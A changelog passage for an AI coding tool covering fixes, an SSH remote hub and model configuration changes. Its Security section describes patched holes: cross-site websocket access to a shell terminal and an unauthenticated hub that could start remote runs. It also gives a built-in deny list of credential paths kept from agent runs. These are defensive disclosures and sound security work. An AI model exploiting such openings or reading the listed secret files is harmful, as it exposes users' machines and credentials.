- **An attachment survives its session's first save as a folder.** The first save that turns a single-file session into a folder stages it in `<name>.tmp/`, then renames it to `<name>/`; the file store kept pointing into `<name>.tmp/`. `/files/serve/<id>` then answered "File bytes missing", the next save dropped the file as vanished ("Unknown file_id"), and a file uploaded in between went to a stray `<name>.tmp/`. The bytes were in `<name>/uploads/` all along; the store now follows the rename. Sessions saved before this fix keep their bytes on disk but are not re-linked. Found by tai.
- **Web: a restored or loaded conversation is shown.** After the startup restore or `/load` the chat stayed empty, saying only "restored N messages". The web app now shows the conversation's turns from `GET /sessions/current/messages` whenever the engine's conversation changes (a restore, `/load`, or a page reload onto a running server), unless a chat is streaming. Found by tai.
- **Web: events in a command's reply are handled.** `processSseEvent` was called for every event a command or REST reply carried except `state_sync`, but was never defined, so those events were dropped. Status, error, warning, `working_dir_changed` and `state_sync` events now go through the same handling as in a chat stream. Found by tai.
- **Web: code blocks in answers are syntax-highlighted**, with the same highlight.js the file views use; a block with no language or an unknown one renders as before. Found by tai.
- **Web: the server badge's tooltip no longer offers a click** ("Click to stop server", "Click to retry") that does nothing; it says to use Leave, or that the app reconnects on its own. Found by tai.
- **`/show`'s tree view spells booleans and null the way the file does.** A JSON `true`, a TOML `publish = false` or a JSON `null` was labelled `True`, `False` or `None`, Python's spelling; it now reads `true`, `false`, `null` in every client that shows the tree. Found by tai.
- **`/edit`: Cancel in the create prompt ends the command.** Choosing Cancel when `/edit` offered to create a missing file answered "File not found: --cancelled" and offered to create a file of that name. It now answers "Cancelled, no file created". Found by tai.
- **A run cancelled during its model call ends `cancelled`, not as a success.** A `/run` makes one model call and never stops to check for a cancel, and a `/task` checks only between tool steps. A cancel that arrived during such a call used to end the run `completed` or `completed_pending_ack` with the full result, which Collect would then offer. Now the run ends `cancelled`, with the reason, and its result is discarded; the model call itself is now stopped too (see "Cancelling a run now stops its model call" under Added). Reported by tai.
- **`/chat` and `/coding_task` answer 409, not 500, when they can't switch model mid-run.** A request that names a provider or model while a response is still in progress is refused, as before, but now with HTTP 409 and the reason, like `POST /providers` and `POST /models`, instead of an unhandled 500. This includes naming the provider already in use. Reported by tai.
- **`/run respond` and `/run resume` are refused in the web client and VSCode too.** A one-off run never parks, and the Python clients already said so; web and VSCode sent the request to the server anyway. Now all four clients answer "a one-off run never parks". A test compares the excluded verbs across Python, web and VSCode. Reported by tai.
- **Gemini tool calls work without google-genai.** Without the `google-genai` SDK, ppxai talks to Gemini through Google's OpenAI-compatible endpoint. There, the call after any tool result failed with a 400 ("Function call is missing a thought_signature"): the endpoint returns a signature on each tool call (`extra_content.google.thought_signature`) and wants it back, and ppxai dropped it. It is now kept in the transcript and sent back. Checked live on `gemini-3.8-flash` with a two-step `read_file` `/task`.
- **Anthropic tool calls work.** A `/task` with tools on Anthropic failed at its first tool call (`KeyError: 'tool'`). The provider named its tool-call fields differently from the engine and wrapped its text in dicts. Both fixed, and checked live: `/task` runs with one and two `read_file` steps completed on `claude-haiku-5-5` and `claude-sonnet-5-5`.
- **`/v1/oneshot` with a JSON schema works on Anthropic.** The gateway takes the OpenAI shape, `response_format: {"type": "json_schema", "json_schema": {"name": ..., "schema": {...}}}`, and the Anthropic provider forwarded it unchanged into `output_config.format`, which Anthropic rejects with a 400 (`Unexpected key 'json_schema'`) on every call. The provider now unwraps it to `{"type": "json_schema", "schema": {...}}`. An Anthropic-shaped value passes through. `{"type": "json_object"}` and shapes it cannot express send no format, so the answer is unconstrained instead of a 400. The `/v1/oneshot` wire shape is unchanged.
- **Two conversations started in the same second no longer share a name.** A new conversation was named `session_<YYYYmmdd_HHMMSS>` alone, so two engine slots created within one second (two `X-Session-Id` clients, found by tai) got the same name: ADR 0018's `?session=` mixed their runs, its `session_mismatch` guard passed between them, and saving both wrote to one session file. New names gain a short random suffix (`session_20261102_224332_3fa9c1`); the prefix and the sortable timestamp stay, and existing sessions keep their names. `GET /status`'s `session_name` (the value runs are stamped with) is now in the ADR 0018 fence.
- **Windows: usage events from two ppxai processes at once are no longer lost.** Windows emulates `O_APPEND` as seek-then-write, so a server and a TUI recording usage at the same moment overwrote each other's lines in `usage-events.jsonl` (measured: 2,112 of 2,401 survived, none reported skipped), and every `/cost` total under-reported. Appends now take an OS lock on a sibling `usage-events.jsonl.lock` on Windows (a non-blocking lock retried with a 1–10 ms backoff for up to 2 s, and never on an event loop: there `record_usage` tries once and hands a busy append to a background thread, so a stuck lock can't freeze a server or TUI; `msvcrt`'s blocking `LK_LOCK` polls once a second and starved under 16 writers), and the log is written in binary mode, so Windows lines end in `\n`, not `\r\n`. macOS and Linux were never affected.
- **Python 3.10: TOML validation and the ppxaide TOML viewers work again.** Three modules used `tomllib`, which arrived in Python 3.11, although ppxai supports 3.10: the syntax validator, the tree viewer and the data viewer. They now fall back to `tomli`, which is a declared dependency on 3.10 only. A test keeps every `tomllib` import paired with the fallback. Found by the Linux test run.
- **ppxaide shows images inside tai.** `detect_image_protocol` now maps `TERM_PROGRAM=tai` to the Kitty graphics protocol, which tai implements (with Unicode-placeholder placements); before, tai fell through to "Terminal does not support image display" unless `PPXAI_IMAGE_PROTOCOL=kitty` was set. The tai rule is checked before the Sixel and `WT_SESSION` rules, so a Windows Terminal session variable leaking into tai doesn't switch it to Sixel. `PPXAI_IMAGE_PROTOCOL` still overrides.
- **Startup is faster with debug logging on.** Every logger wrote the version banner, and each banner ran `git rev-parse`, so startup spawned git 16 times. A spawn costs about 1 s on some Windows hosts. The commit is now looked up once per process. On Windows, `ppxai-server --owned` run from source reaches its first line in 6.9 s instead of 14 s.
- **ppxai-desktop: a server that fails to start in time is stopped completely.** On the start-up timeout the launcher called `terminate()` on the server it spawned. The installed `ppxai-server` is a PyInstaller one-file build, so that process is only the bootloader, and on Windows the real server kept running and holding port 54320. The launcher now stops the whole tree: `taskkill /T /F` on Windows, the process group on macOS/Linux.
- **VSCode: Start Server no longer gets its server killed ~3 s after start in a workspace with a `.venv`.** The Start button typed the server command into a shell terminal; Python Environments (default `autoActivationType: command`) runs `source .venv/bin/activate` in every new shell terminal ~5 s after it opens, VS Code sends Ctrl+C to the busy terminal first, and the server stopped with `reason: ctrl_c`. The `ppxai-server` terminal is now a pseudoterminal: the extension spawns the server and shows its output, with no shell and input ignored (Stop Server stops it; closing the terminal still does too). A Start while one is in flight now joins it instead of killing the half-started server, and a server that exits during startup is reported at once instead of after ~37 s of retries.
- **VSCode on Windows: closing the `ppxai-server` terminal stops the server again, instead of orphaning it.** The installed `ppxai-server.exe` is a PyInstaller one-file build, so the process the extension spawns is a bootloader and the server is its child; closing the terminal killed only the bootloader. The server kept running and kept port 54320, the next Start's server failed to bind, and the panel quietly reattached to the leftover server. Closing the terminal, Start replacing a stale terminal, and VS Code shutting down now all stop the server the way Stop Server does: `/shutdown` first (the server logs `reason: api_request`), then, if it is still running after 5 s, `taskkill /T` on Windows or a kill elsewhere. VS Code now waits for that on shutdown.
- **`ppxai-server` says why it stopped when its port is taken.** A server that could not bind (another server already on the port, address not available) logged `stopped (… reason: unknown)` after uvicorn's error line; it now says `reason: bind_failed`. A recorded reason (`ctrl_c`, `signal`, `api_request`, `idle_timeout`) still wins.
- **VSCode: no schema-guard warning while no server is connected.** Focusing the panel before Start or after Stop re-anchored to an empty port and logged "could not verify the server's AppState shape - fetch failed", blaming an older server. The focus re-anchor now returns early when no server is running (the next connect runs the check itself), and the guard words the two failures apart: an HTTP error keeps the older-server hint, a request nothing answered says "the server did not answer".
- **Sub-agents need `spawn_subagent` in the grant, and now the docs say so.** A `/task` only gets the `spawn_subagent` tool when it is in `--tools` (nothing adds it). `docs/task-agent-guide.md` and `/task help` now say so, and a model that calls it without the grant is told how to grant it. Reported by tai.
- **The sub-agent consent prompt reads as plain lines.** It used to show the task and tools as a Python repr (`'task text' tools=['read_file']`). It now shows "Start a sub-agent?" with a `task:` line and a `tools:` line. Reported by tai.
- **Tests: the three web-UI schema-injection tests run on a host with no installed web UI**, against the checkout's `ppxai/web`; they used to skip there.
- **ppxai-desktop opens the SSH hub unlocked.** With `remote.hosts` configured, the launcher opened the plain URL, so the SSH Launcher said "The SSH hub is locked". It now opens the hub's unlock URL, reading the token the server keeps at `~/.ppxai/run/hub-token` with the server's own checks (a regular file, no group or other access); the token is not printed. This works for a server the launcher starts and for one already running. `ppxai-server --open` already did this.
- **The opt-in `commit-msg` hook catches the Claude Code attribution line on Windows.** Under a UTF-8 locale Git Bash's `grep` did not match the line's leading emoji, so the line passed. The hook now runs its ASCII patterns with `LC_ALL=C`.
## [1.19.4] - 2026-10-12

Branch: `feature/v1.19.4`, which carries `fix/v1.19.4` (the websocket security patch, from master @ v1.19.3) plus ADR 0013's SSH remote hub and the model and config fixes below. The owner decided on 2026-10-11 that all of it ships as 1.19.4.

### Security

- **Websocket connections now get the same Host, Origin and auth checks as HTTP requests.** Until now, any web page the user visited could open `ws://127.0.0.1:<port>/ws/terminal` on a running `ppxai-server` or `ppxai-desktop` and run shell commands in a server-side terminal. Setting `PPXAI_API_TOKEN` did not prevent it. The server's Host check, bearer-token gate and CORS policy are HTTP middleware, which never sees a websocket, and browsers do not apply CORS to websockets. On the k8s coder deployment the `SameSite=Lax` session cookie kept other sites out, but not pages on the same parent domain. A websocket handshake is now refused (HTTP 403) unless its Host passes the same allowlist as HTTP, its Origin (if it sends one) is an allowed origin (`PPXAI_ALLOWED_ORIGINS`, loopback, or the server's own origin), and the bearer gate passes as it would for a GET of the same path. The web UI's own terminal, the coder pods' terminal and a same-origin gateway UI keep working. Found while building ADR 0013's hub proxy; reproduced with a live server and pinned by `tests/test_websocket_guard.py`.

- **The SSH hub needs a token; loopback alone no longer gets in.** Any local program, including another OS user's, could call `/hub/*` and `/h/<host>/<id>/...` on the local server without a token, and the hub then added the remote server's token: starting `/task` runs or opening a terminal on every configured remote host. A same-origin check could not stop it, because a non-browser can send any `Origin`. The hub now keeps a token in `~/.ppxai/run/hub-token` (0600, directory 0700, kept across restarts) and requires it on every hub request, websocket included, as the `ppxai_hub` cookie (HttpOnly, SameSite=Strict) or the `X-Ppxai-Hub-Token` header; otherwise 401 `hub_auth_required`. `GET /hub/auth?token=…` sets the cookie and redirects (same-origin `next` only). `ppxai-server` prints that URL at startup when the hub is on, and `ppxai-desktop` opens the browser on it. The launcher shows a locked message instead of hiding the hub. Neither credential is forwarded to a remote, and a remote's `Set-Cookie: ppxai_hub` is dropped. Found by code reading on 2026-10-11 (`docs/research/2026-10-11-ssh-hub-remote-control-and-agent-collaboration.md`); pinned by `tests/test_remote_hub.py` (`TestHubToken`, `TestHubAuthEndpoint`, `TestHubTokenFile`; 22 of them fail with the check disabled) and the e2e and launcher tests.

- **`/task` runs are confined to their working folder by default, and credentials are always out of reach** (debt Item 46, owner decision 2026-10-11). Until now `execution.task.sandbox.enforcement` defaulted to `"off"`: once the task tier was enabled, a run granted `read_file` could read any file the process could, `~/.ppxai/.env` included, with no prompt. It now defaults to `"in_process"`, and the seal confines a run TO its requested folder: `--work-dir`, or the session's folder (the web and VSCode controllers already sent it; the TUI `/task` now does too) is the run's writable root and a read root, plus `read_paths.allow` and the skills/specs folders. Before, the seal always moved the run to an empty scratch folder and ignored `--work-dir` (`workdir_ignored` is still in the response, now always false); a run with no folder at all, such as a bare API call, still gets one. A built-in deny list (`BUILTIN_DENY`: `.env`, `.env.*`, `.ssh`, `.gnupg`, `.aws`, `.azure`, `.kube`, `.docker`, `.netrc`, `.git-credentials`, `.npmrc`, `.pypirc`, SSH key files, `~/.ppxai/run`, `~/.ppxai/tokens*`, `~/.config/gcloud`, `~/.config/gh`) applies to reads and writes whether the seal is on or off; `read_paths.builtin_deny: false` opts out. An operator's `read_paths.deny` now applies with the seal off too (it was inert). A config that says `enforcement: "off"` explicitly stays unconfined apart from the deny lists. Runs whose grant has no file tool (every `/v1/oneshot`) are unaffected and get no scratch folder. Pinned by `tests/test_filesystem_policy.py::TestBuiltinDenyAndSealOff`, `tests/test_agent_runs.py::TestWorkdirAlignment` and `tests/test_task_session_workdir.py`.

- **ppxai refuses to start while the config still has `tools.agent.sandbox`** (debt Item 46, owner decision 2026-10-11). ADR 0010 moved it to `execution.task.sandbox` with no dual-read, so a configured filesystem jail (`enforcement: "in_process"`) was silently dropped on upgrade: the seal reverted to `"off"` and the `read_paths.deny` list (.env, .ssh, secrets) stopped applying to `/task` runs. `config.initialize()` now raises `RetiredSecurityKeyError` naming the file and the move; `ppxai`, `ppxaide`, `ppxai-server` and `ppxai-desktop` exit with that message, and an embedder's `EngineClient()` raises it. It refuses even when `execution.task.sandbox` is also set, since which block was meant is not ours to guess. Only this security-class key refuses; `/doctor` still warns about the other moved keys. Pinned by `tests/test_retired_security_key_refusal.py`.

### Added — SSH remote hub and SSH Launcher (ADR 0013)

- New package `ppxai/remote/`, used by the hub below. `RemoteTransport` is the Protocol the hub will reach remote hosts through: run a command, forward a local endpoint to a remote unix socket, close. `OpenSSHTransport` implements it over the user's own `ssh`, so SSH config aliases, the agent, `ProxyJump`, hardware keys and `known_hosts` work unchanged and ppxai stores none of them. Every invocation uses `BatchMode=yes`, so a missing key or an unknown host key fails at once instead of waiting on a prompt. The remote command is quoted in one place and refuses line breaks. OpenSSH's failures map to typed errors that keep its stderr verbatim. On POSIX a forward's local end is a unix socket in a private directory. The package may not import the engine or the command layer (fenced).
- `RemoteSessionManager` (ADR 0013 phase 3): lists the announced servers on a configured host, launches a detached one in a chosen directory, attaches (forward, then `/health` with the server's token), detaches without stopping the server, and stops a server by asking it (`POST /shutdown`), never by signalling a pid. Each attachment runs the ADR's state machine, plus a terminal `gone` for a server that left the host's registry, and reports every transition to subscribers. A degraded attachment is retried with capped exponential backoff. A remote `ppxai-server` without the hub's registry contract is refused with its version (see below), and a registry entry with an unknown contract number is refused naming both numbers, without hiding the host's other servers. `remote.hosts` entries are validated (URL-safe `id`, `local` reserved, one ssh destination, unknown keys refused) but not yet read from config.
- The hub (ADR 0013 phase 4), off unless `remote.hosts` names a host: the local `ppxai-server` then proxies `/h/<host>/<server>/` to that remote server, streaming both ways and bridging websockets. It adds the remote's token itself and never sends it to the browser. A forward that refuses is a 502 `remote_unreachable`; one that accepts but sends no response headers within 660 s is a 504 `remote_timeout` (the deadline covers only the headers, so streams stay open, and it sits past the OpenAI SDK's 600 s read timeout so a slow `/v1/oneshot` still gets its own answer). A `/hub/*` API lists hosts and servers and launches, attaches, detaches and stops them. The hub answers only direct loopback requests, and anything that changes state must also come from the same origin. With no `remote.hosts` every hub path answers exactly like an unknown path and nothing is started, so the k8s coder pods are unaffected (pinned by `tests/test_remote_hub_coder_fence.py`). A malformed `remote` block is logged and leaves the hub off. `remote` is now read from `ppxai-config.json`.
- The web UI served through the hub now talks to the remote server: it recognises the `/h/<host>/<server>` prefix next to coder's `/s/<slug>` (before, its API calls escaped to the local hub server). Its Leave button detaches from the remote instead of stopping anything.
- The SSH Launcher (ADR 0013 phase 5): on a hub, a header "SSH" button (the ppxai speech bubble with a `>_` prompt) opens a pane beside the chat that lists the configured hosts and each host's ppxai servers, with their attachment state and, for attached servers, session and active-run counts. It launches a server in a chosen directory, opens a server's own web UI in a new browser tab (one tab per server), detaches, and stops (after asking). Leave on a remote page now detaches and returns to the launcher. A remote page shows its host in a header badge and the tab title. Without `remote.hosts` the button never appears.
- A proxied request with `X-Ppxai-Hub-Attach: no` never attaches a server; the hub answers 503 instead. The launcher's count reads use it, so a refresh cannot undo a Detach.
- A packaged `ppxai-server --uds --announce` now runs in, and reports as its `workdir`, the directory it was launched in. It used to use the binary's own directory, because the packaged entry script changes into it.
- A packaged `ppxai-server --detach` (what the hub launches on a remote host) no longer runs out of a deleted directory. The one-file build unpacks itself to `/tmp/_MEI…` and deletes that directory when the launching process exits; the detached server was forked from that process, so after the launcher returned, the first file it opened lazily was missing. Every chat on a hub-launched server failed with `No such file or directory: '/tmp/_MEI…/base_library.zip'`, and the PowerPoint tools reported python-pptx as missing. A packaged launcher now starts its own executable again as an independent instance (`PYINSTALLER_RESET_ENVIRONMENT=1`, its own session) that unpacks and later removes its own copy; a source install still forks. Found in the owner's live SSH Launcher test; proven on a real one-file Linux build (the unpack directory survives the launcher, python-pptx loads, and nothing is left in `/tmp` after `POST /shutdown`); unit-pinned by `tests/test_detach_frozen.py`.
- The hub refuses a remote `ppxai-server` built before that fix, before starting anything on the host. Such a build launched fine and then failed every chat, and its version number could not show it (the fix did not change it). The registry entry moves to contract 2 (same fields; it now also means "`--detach` works from a one-file build"), the hub no longer reads contract 1, and a new `ppxai-server --registry-contract` prints the contract a binary writes. The hub runs it before every launch: a binary without the flag, or with a contract the hub does not read, is refused with its version and a hint to install the hub's version or rebuild from the same source. Existing contract-1 servers are listed as refused, not hidden. Remote hosts therefore need a build from this commit or later.
- The SSH Launcher has a Playwright spec, `tests/e2e/ssh-launcher.spec.ts` (`npm run test:ssh` in `tests/e2e/`, POSIX only). It drives a real hub and a real remote `ppxai-server` through `tests/fake_ssh.py`, so no host or key is needed.
- ADR 0013 is accepted (owner, 2026-09-29).

### Fixed

- **Model hints from AGENTS.md are no longer sent twice when two scopes carry the same file.** The global `~/.ppxai/AGENTS.md`, the project's and a subdirectory's are merged additively; a global file copied from a project's (the common way to start one) doubled every provider and model hint in the system prompt. A hint already present under the same provider or pattern is now skipped; a hint only one scope has is still added (`tests/test_bootstrap_context.py::test_merged_hints_are_not_sent_twice`).
- **The benchmark's `respects_tool_failure` test no longer fails every model.** It offered tools on the follow-up turn but read only the reply's text; every model reacted to the failed test run by re-running it (a tool call, empty text), which the test scored as "didn't acknowledge the failures" (all 18 results of the 2026-10-03 runs). A retry is now answered with the same failure, up to twice, and the last round withholds the tools so the model has to report. Past results for this test (weight 2.0, a gate test) are invalid for every model, so earlier overall scores are understated; re-run for exact numbers. Pinned by `tests/test_benchmark_harness_integrity.py::TestRespectsToolFailureAcceptsARetry`.
- **`qwen/qwen3.8-27b` no longer ends a turn with an empty reply; the example config sets its reasoning effort to low.** With no effort sent, it sometimes answered a tool result with nothing at all (10 of 108 tests in the 2026-10-11 re-run), which scored 83.8. On the 12 hallucination and agent-loop tests, 3 runs per setup: effort low 91.3, effort high 87.0, the model's own sampling defaults 80.4, as configured 73.9, fp8-only routing 73.9. With `extra_body: {"reasoning": {"effort": "low"}}` on the model entry, the full suite scored 98.4 / 96.4 / 96.9 (median 96.9, level with `gpt-5.6-terra`), with no empty replies, in ~230 s per run instead of ~580 s. `qwen/qwen3.7-flash` showed no gain (81.0 against 80.2), so only the qwen3.8 entry sets it. Existing configs need the same `extra_body` line on their qwen3.8 row to get the fix.
- **The PyInstaller specs name the provider modules that exist.** `ppxai.spec` and `ppxai-server.spec` still listed `ppxai.engine.providers.perplexity` (deleted by ADR 0015) and never listed `openai_native` or `anthropic`; `ppxai-server.spec` also listed `ppxai.engine.model_profiles` (retired with debt Item 65) and `cachetools` (no longer installed). The binaries worked only because static imports pulled the providers in; the server build logged the two dead entries as errors. Tests in `tests/test_pyinstaller_spec_completeness.py` now hold both specs to the provider modules on disk, in both directions, and every `ppxai.*` entry in all four specs to a module that exists.
- **The web, VSCode and TUI `/task` launchers no longer carry a "--work-dir ignored" warning that cannot fire.** Since the sandbox change above, a sealed run is confined to its folder and `workdir_ignored` is always false; the server keeps the field for older clients, and its API description says so.
- **The SSH-launcher Playwright spec gets 90 s per test** (it ran at the 30 s default and failed 3–4 runs in 5). Each remote `ppxai-server` probe pays ~3 s of start-up imports, so launching took ~22 s and stopping up to ~30 s. ADR 0016 (accepted for v1.19.5) removes that cost.

- **Nothing ppxai ships still points at a Gemini 2.5 model ahead of the line's 2026-10-16 sunset (earliest).** The shipped configs had already dropped every 2.5 row. The Gemini provider's stand-in model for a call with no target model was still `gemini-2.5-pro`; it is now the shipped default, `gemini-3.8-flash`, so such a call also honours that model's sampling restrictions instead of sending `temperature`/`top_p`. The autorouter guide's examples, the multimodal model reference and the google-genai upgrade gate in `docs/known-issues.md` now name 3.x models; the gate notes that its recorded 2.5-flash scores are no baseline for 3.8-flash. `/doctor` already lists the three 2.5 models with replacements (`gemini-3.1-pro-preview`, `gemini-3.6-flash`, `gemini-3.1-flash-lite`) and reports them shut down from 2026-10-16; their seed rows stay for anyone still calling them until Google turns them off.

- **`gemini-3.5-flash` is deprecated: Google now auto-redirects every request to `gemini-3.6-flash`** (notice received 2026-10-11). Requests still succeed, so nothing broke, but ppxai described it wrongly. `/doctor` recommended it as "still supported" and did not list it as deprecated; it now lists it with replacement `gemini-3.6-flash`. Its built-in row now restricts temperature/top_p/top_k like the 3.6 row, since 3.6 is the model answering. The example config no longer lists it. The repo config keeps it marked `__comment_RETIRES` and prices it at 3.6 billing ($0.75/$3.75 promotional, was $1.50/$9.00). `docs/provider-setup.md` shows `gemini-3.6-flash` instead.

- **`gpt-5.6*`, `gpt-6-sol` and `gpt-6-luna` call tools natively without a config row.** Their measured facts (native function calling over Responses, serial, 128k max tokens) lived only in the example config; an operator without those rows got the `prompt_based` floor. They are now seed rows in `ppxai/engine/model_facts.py`. Terra's native behaviour is benchmarked; sol and luna rest on one native call each (2026-10-03), and their tier `A` is assumed.

- **OpenRouter's Claude 4.7+ ids no longer 404, and the example's OpenRouter model list is current.** Measured 2026-10-08 under the shipped `require_parameters` routing: `anthropic/claude-{sonnet,opus,haiku}-5.5` each answer 404 "No endpoints found that can handle the requested parameters" to `temperature` alone and to `top_p` alone, and the OpenRouter block sends both from `generation_params`. New global seed rows (`anthropic/claude-*-5*`, `-4.7*`, `-4.8*`) restrict the three sampling params and state native tools (one tool call each, measured), so `OpenAICompatibleProvider` drops them; `tests/test_aggregator_claude_facts.py`. The example's seven OpenRouter rows (claude-sonnet-4 / opus-4 / haiku, deepseek-r1, llama-3.1-70b/405b, gemini-2.0-flash) were two generations old (405b no longer listed); they are replaced from the live catalog by claude-sonnet/opus/haiku-5.5, deepseek-v4.1-flash and llama-4-maverick, each live-probed with a tool call. Not added: llama-4-scout (no endpoint satisfies `data_collection: deny`) and a Gemini row (use the native `gemini` provider).

- **`/doctor` knows OpenAI's current deprecations.** The OpenAI table was last checked 2026-04-12 and had 16 rows; it now has every exact model id on OpenAI's deprecations page as of 2026-10-02 (83), including the 2026-10-01 announcement that retires `gpt-5.3-codex`, `gpt-5.4-nano` and `gpt-5.1` on 2027-04-01. Several old rows pointed at replacements that had since shut down themselves (`chatgpt-4o-latest` → `gpt-5.1-chat-latest`, `codex-mini-latest` → `gpt-5.1-codex-mini`, both gone 2026-07-23); every replacement now names a live model. `gpt-5.3-codex` is no longer a model `/doctor` recommends adopting, and both deprecated models left the example config (new installs); the root config keeps them, marked, until shutdown. OpenAI's replacements `gpt-6-sol` ($2/$10 per MTok) and `gpt-6-luna` ($0.10/$0.50) are now in both shipped configs, priced from OpenAI's model pages and on the Responses wire (OpenAI's Chat Completions allows function calling with them only at `reasoning_effort: none`). Each was called once with a function tool and answered with a native tool call; both were benchmarked 2026-10-03 (see Documentation below).

- **No hint tells a user to `pip install ppxai` any more.** ppxai is not on PyPI, and the `ppxai` name there belongs to an unrelated project, so the error messages for a missing extra (`pip install 'ppxai[data]'` from the PDF, Excel and PowerPoint tools, file preprocessing and the YAML/HCL parsers; `ppxai[gemini]`, `ppxai[anthropic]`, `ppxai[tui]`) sent users to someone else's package. They now come from one helper, `ppxai.constants.install_extra_hint()`: `uv sync --extra X` in a checkout, or `pip install "ppxai[X] @ git+https://github.com/rcconsult/ppxai"`. The VS Code extension README, `docs/ANTHROPIC-PROVIDER.md`, `ROADMAP.md` and the bug-report template are corrected too. `tests/test_no_pypi_install_hints.py` fails on any bare `pip`/`pip3`/`pipx`/`uv pip` install of `ppxai` outside the changelog and archived docs. Found by macOS-builder.
- **Behind a corporate proxy, local connections no longer go to the proxy.** With `HTTP_PROXY` set, httpx and urllib sent even `localhost`/`127.0.0.1` requests to the proxy. So the `/preview` proxy forwarded every request to the corporate proxy, the preview-backend readiness poll took the proxy's own reply as "up", `ppxai-desktop` never saw its local server and gave up after 30 s, and `scripts/gateway-smoke.py` / `trial-task-lifecycle.py` probed a local gateway through the proxy. These loopback clients now ignore the proxy environment (the two scripts only for a loopback `--base-url`; a remote gateway still uses the proxy). Found by macOS-builder while writing `docs/lessons/loopback-http-hops-must-not-read-proxy-env.md`; pinned by `tests/test_loopback_clients_ignore_proxy.py` against a recording stand-in proxy.
- **A provider at a local address no longer goes through the corporate proxy.** An OpenAI-compatible provider whose `base_url` is `localhost` or a loopback address (a local vLLM, Ollama or LM Studio, or an SSH forward), the vision sidecar at such an endpoint, and `/doctor`'s probe of it all sent their requests to `HTTP_PROXY` when it was set. These three now skip the proxy for a loopback URL only (`ppxai/config/network.py::is_loopback_url`); a hosted provider still uses the proxy. Reported by the ppxai-sre maintainers, who measured it on a copy of the provider client's setup; pinned by `tests/test_loopback_clients_ignore_proxy.py`.
- **Saving the config, a session, the restore pointer or `usage.json` can no longer leave the file empty.** All four were written by truncating the file and then writing it, so a read that landed mid-save saw an empty file (`Invalid JSON in config file ... line 1 column 1`), and a crash mid-save left it empty — the user's hand-edited `ppxai-config.json` included (every `/debug-log`-style toggle saves it). They now write a temp file in the same directory and rename it over the target (`common/atomic_file.write_json_atomic`), so readers see the old file or the new one. A symlinked config stays a symlink, an existing file keeps its permissions, and a newly created one is owner-only (0600). Found by wsl2-builder as a parallel-suite flake in `tests/test_usage_integration.py`; pinned by `tests/test_atomic_json_write.py`, whose concurrent-reader test fails on the old write.
- **A failed read no longer wipes the config or `usage.json`, and a Windows save no longer fails under a concurrent reader.** Toggling a setting while `ppxai-config.json` could not be read (mid-edit, locked, invalid JSON) saved `{}` plus that one key over the whole file; it now applies the setting to the running session only and leaves the file alone. A corrupt `usage.json` is moved aside to `usage.json.corrupt-<timestamp>` before a fresh one starts, and one that cannot be read is never saved over. Reads of the config, sessions, the restore pointer and usage retry the brief Windows sharing violation around a rename (`common/atomic_file.read_json`). On Windows a rename over a file a reader holds open is denied, so the atomic save retries about 1 s with jitter; if it is still denied the save fails with the old file intact (a settings toggle then applies to the running session only) — it never falls back to a truncating write. Windows writer failure found by ppxai-64.
- **The example config no longer overrides measured model facts, and `gpt-5.6*` / `gpt-6-sol` / `gpt-6-luna` reach the Responses API without a config row.** A config row outranks the shipped seed, and the example config, which operators copy, contradicted its seeds on 10 rows. Five Gemini/Gemma rows said `chat_completions` (seed `generate_content`; inert at runtime, since `GeminiProvider` always uses its own wire); four of them, plus `gpt-5.4-mini`, said serial against the v1.19.2 measurements (seed parallel), so ppxai ran one tool call per turn and dropped the rest. `gpt-5.5-pro` said `chat_completions`, where it 404s ("not a chat model", measured 2026-08-31). The other direction was a code gap: `gpt-5.6-terra`, `gpt-6-sol` and `gpt-6-luna` 400 on any tool over Chat Completions, and only the example rows said `responses`; an operator without those rows fell to the unmeasured floor (Chat Completions, `prompt_based` tools — no 400, but no native tool calling). They are now in `RESPONSES_WIRE_GLOBS`, and so is `gpt-5.4-pro`, which 404s on Chat Completions ("not a chat model", probed 2026-10-08) although its `gpt-5.4*` seed and the example said `chat_completions`. `gpt-6-sol` / `gpt-6-luna` go back to serial until someone measures them (only one call each was observed). `tests/test_adr0012_migration_fence.py::TestTheExampleAgreesWithItsSeeds` fails on any example row that contradicts its provider-aware seed on `wire_protocol` or `parallel_tool_calls`, and has no exemption list.
- **`--agents-md without` benchmark runs no longer carry AGENTS.md hints.** `EngineClient`'s constructor loads AGENTS.md (since v1.14.0); the runner only skipped a second load, so a "without" run still sent the full hint set (an 11 KB prompt in the 2026-10-08 check) and every WITH/WITHOUT delta since the v1.17.4 hint-injection fix compared two hinted runs. The runner now clears the loaded context in that mode. Result files also record which hints a run sent (`metadata.agents_md_hints`: prompt length, hint counts, matched model patterns); before this, only `-d` debug logs showed it, and the 2026-10-03 OpenRouter qwen runs were recorded as "with" while matching no hint at all.
- **Gemini 3.6 and newer are no longer sent `temperature` / `top_p` / `top_k`.** Google's deprecation notice (2026-10): sampling parameters have been fixed at their defaults since Gemini 3.6 Flash, and the upcoming models answer 400 INVALID_ARGUMENT when they are present. ppxai sent `temperature` and `top_p` from the provider's `generation_params` on every Gemini chat and oneshot request (0.2 / 0.9 in the shipped configs). `GeminiProvider` now honours the model facts' `restricted_params`, which the 3.6 / 3.7 / 3.8 Flash rows and the floor for unlisted (newer) Gemini models set to all three; the OpenAI-compatible fallback (no `google-genai`) honours them too. 3.5 Flash, 3.1 and Gemma 4 still get them. The shipped configs drop the Gemini `generation_params` block. `thinking_budget` was never sent; ppxai uses `include_thoughts` plus the optional `options.thinking_level`. Pinned by `tests/test_gemini_restricted_sampling.py` (7 of its tests fail with the provider change reverted) and by `TestTheExampleAgreesWithItsSeeds`, which now also compares `restricted_params`.

### Documentation

- **Links in `docs/archive/` resolve again** (debt Item 85). 357 relative links had gone stale as documents moved into archive subfolders: about 320 now point at the moved targets, 29 whose targets were deleted are plain text. `tests/test_docs_consistency.py::TestDocLinksResolve` now checks the archive too, with five listed non-links (illustrative examples and code) exempt.
